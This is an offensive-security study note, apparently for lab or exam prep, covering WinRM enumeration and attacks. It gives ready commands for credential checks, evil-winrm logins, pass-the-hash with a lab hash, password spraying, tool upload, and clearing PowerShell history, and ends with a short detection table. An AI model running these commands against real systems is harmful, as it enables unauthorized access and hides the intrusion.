# 💻 14_WinRM
> 🏛️ [[🏛️ HOME]]  ·  [[🗂️ ENUM_HUB]]

## 14 — WinRM Enumeration & Attacks

> [!TLDR]
> **WHEN:** Port 5985 (HTTP) or 5986 (HTTPS) is open.
>
> **FLOW:** CHECK ACCESS → CONNECT (Evil-WinRM) → PASS-THE-HASH → EXECUTE PS1
>
> **PRIMARY CHECKS:** `curl`, `evil-winrm`, `netexec`
>
> **GOAL:** Gain a stable, interactive PowerShell shell for enumeration, lateral movement, and script execution.

---

## 🎯 OBJECTIVE

Leverage Windows Remote Management (WinRM) to execute commands remotely. WinRM is often less monitored than RDP and provides a native PowerShell environment, making it ideal for running enumeration scripts like BloodHound or PowerView.

---

# 🔎 01 — DISCOVERY

## Automated

```bash
# NetExec (CrackMapExec successor) - Check WinRM Access
netexec winrm 172.16.5.25 -u forend -p Klmcargo2
netexec winrm 172.16.5.25 -u forend -H 2b576acbe6bcfda7294d6bd18041b8fe

# Nmap Service Detection
nmap -p 5985,5986 --script http-winrm-info 172.16.5.25
```

## Manual

### Connectivity Check

```bash
# Check if WS-Man endpoint is responsive
curl http://172.16.5.25:5985/wsman

# Expected: HTTP 405 Method Not Allowed (Service is up)
# Expected: HTTP 401 Unauthorized (Auth required)
```

> [!CHECK]  
> **Look for:**
> - Port 5985 (HTTP) or 5986 (HTTPS).
> - User must be in `Remote Management Users` or `Administrators` group.
> - WinRM service must be running (`winrm quickconfig`).

---

# 🧭 02 — DECISION TREE

```text
                     WINRM PORT OPEN
                          │
                          ▼
                 Valid Creds/Hash?
                    │           │
                   YES          NO
                    │           │
                    ▼           ▼
              Connect       Password Spray
              (Evil-WinRM)  (NetExec/Hydra)
                    │           │
                    ▼           ▼
              PowerShell Shell  Success?
                    │           │
                    ▼         YES
              Upload Scripts    │
              (BloodHound)      ▼
                    │       Connect
                    ▼           │
              Enumerate AD      ▼
                    │       Execute Commands
                    ▼
              Lateral Movement
```

---

# 💥 03 — EXPLOITATION

## Attack Vector 1 — Interactive Shell (Evil-WinRM)

> [!WHEN]  
> You have valid credentials or an NTLM hash.

### CHECK

```bash
# Verify user has WinRM rights
netexec winrm 172.16.5.25 -u forend -p Klmcargo2
```

### EXPLOIT

```bash
# Standard Login
evil-winrm -i 172.16.5.25 -u forend -p Klmcargo2

# Pass-the-Hash (No password needed)
evil-winrm -i 172.16.5.25 -u forend -H 2b576acbe6bcfda7294d6bd18041b8fe

# Load Custom Scripts Directory
evil-winrm -i 172.16.5.25 -u forend -p Klmcargo2 -s /path/to/local/scripts/
```

### VERIFY

```powershell
# Inside Evil-WinRM
whoami
ipconfig
```

---

## Attack Vector 2 — Script Execution & Upload

> [!WHEN]  
> You need to run complex PowerShell tools (e.g., BloodHound, Mimikatz).

### EXPLOIT

```powershell
# Upload a file from local machine to target
upload /home/kali/PowerView.ps1 C:\Users\Public\PowerView.ps1

# Download a file from target to local
download C:\Users\Administrator\Desktop\flag.txt ./flag.txt

# Execute loaded script (if using -s flag)
Invoke-BloodHound -CollectionMethod All
```

> [!WARNING]  
> Avoid downloading large binaries directly via WinRM if possible; use `certutil` or `bitsadmin` for faster transfers if the shell is unstable.

---

## Attack Vector 3 — Password Spraying

> [!WHEN]  
> You have a list of users but no confirmed access.

### EXPLOIT

```bash
# NetExec Spraying
netexec winrm 172.16.5.25 -u users.txt -p passwords.txt --continue-on-success

# Hydra (Less reliable for WinRM)
hydra -L users.txt -p 'Password123!' winrm://172.16.5.25
```

---

# 🧪 04 — VERIFICATION

After exploitation:

```powershell
# Check Group Membership
net user %USERNAME%

# Check WinRM Configuration
winrm get winrm/config
```

> [!SUCCESS]  
> You have an interactive PowerShell session with remote execution capabilities.

---

# 🧹 05 — CLEANUP

> [!WARNING]  
> Remove uploaded scripts and clear PowerShell history.

```powershell
# Delete uploaded files
del C:\Users\Public\PowerView.ps1

# Clear History
Remove-Item (Get-PSReadlineOption).HistorySavePath
```

---

# 🗺️ 06 — EXAM MENTAL MODEL

```text
WINRM ATTACKS
│
├── Check Port (5985/5986)
├── Validate Creds (NetExec)
├── Connect (Evil-WinRM)
├── Pass-the-Hash (If supported)
└── Upload/Run PS1 Scripts
```

---

# ⚡ 07 — QUICK REFERENCE

|Goal|Command|
|---|---|
|Check Access|`curl http://172.16.5.25:5985/wsman`|
|Connect|`evil-winrm -i 172.16.5.25 -u forend -p Klmcargo2`|
|Pass-the-Hash|`evil-winrm -i 172.16.5.25 -u forend -H <HASH>`|
|Upload File|`upload local.txt remote.txt`|
|Download File|`download remote.txt local.txt`|
|Load Scripts|`evil-winrm ... -s /local/scripts/`|
|NetExec Check|`netexec winrm 172.16.5.25 -u u -p p`|

---

# 🛡️ 08 — DEFENSIVE NOTES

|Attack Vector|Detection|Mitigation|
|---|---|---|
|Unauthorized Access|Event ID 4624/4625|Restrict WinRM to Admins only|
|Pass-the-Hash|Event ID 4624 (Logon Type 3)|Enable Credential Guard|
|Script Execution|Process Creation (powershell.exe)|Constrained Language Mode|
|Brute Force|Failed login spikes|Account Lockout Policy|

---

# 🧠 09 — MUST REMEMBER

> [!ABSTRACT]  
> **WinRM is the pentester's best friend on Windows.** It gives you a full PowerShell console without the lag of RDP. If you have a hash, try PtH immediately—it often works where RDP fails.

> [!TLDR]  
> **1. Check Port → 2. Validate Creds → 3. Evil-WinRM → 4. Upload Tools → 5. Enumerate.**

---

Next: **15_HTTP**?

---
> [!INFO] 🗂️ Navigation
> Section hub → [[🗂️ ENUM_HUB]]  ·  Manual home → [[README]]

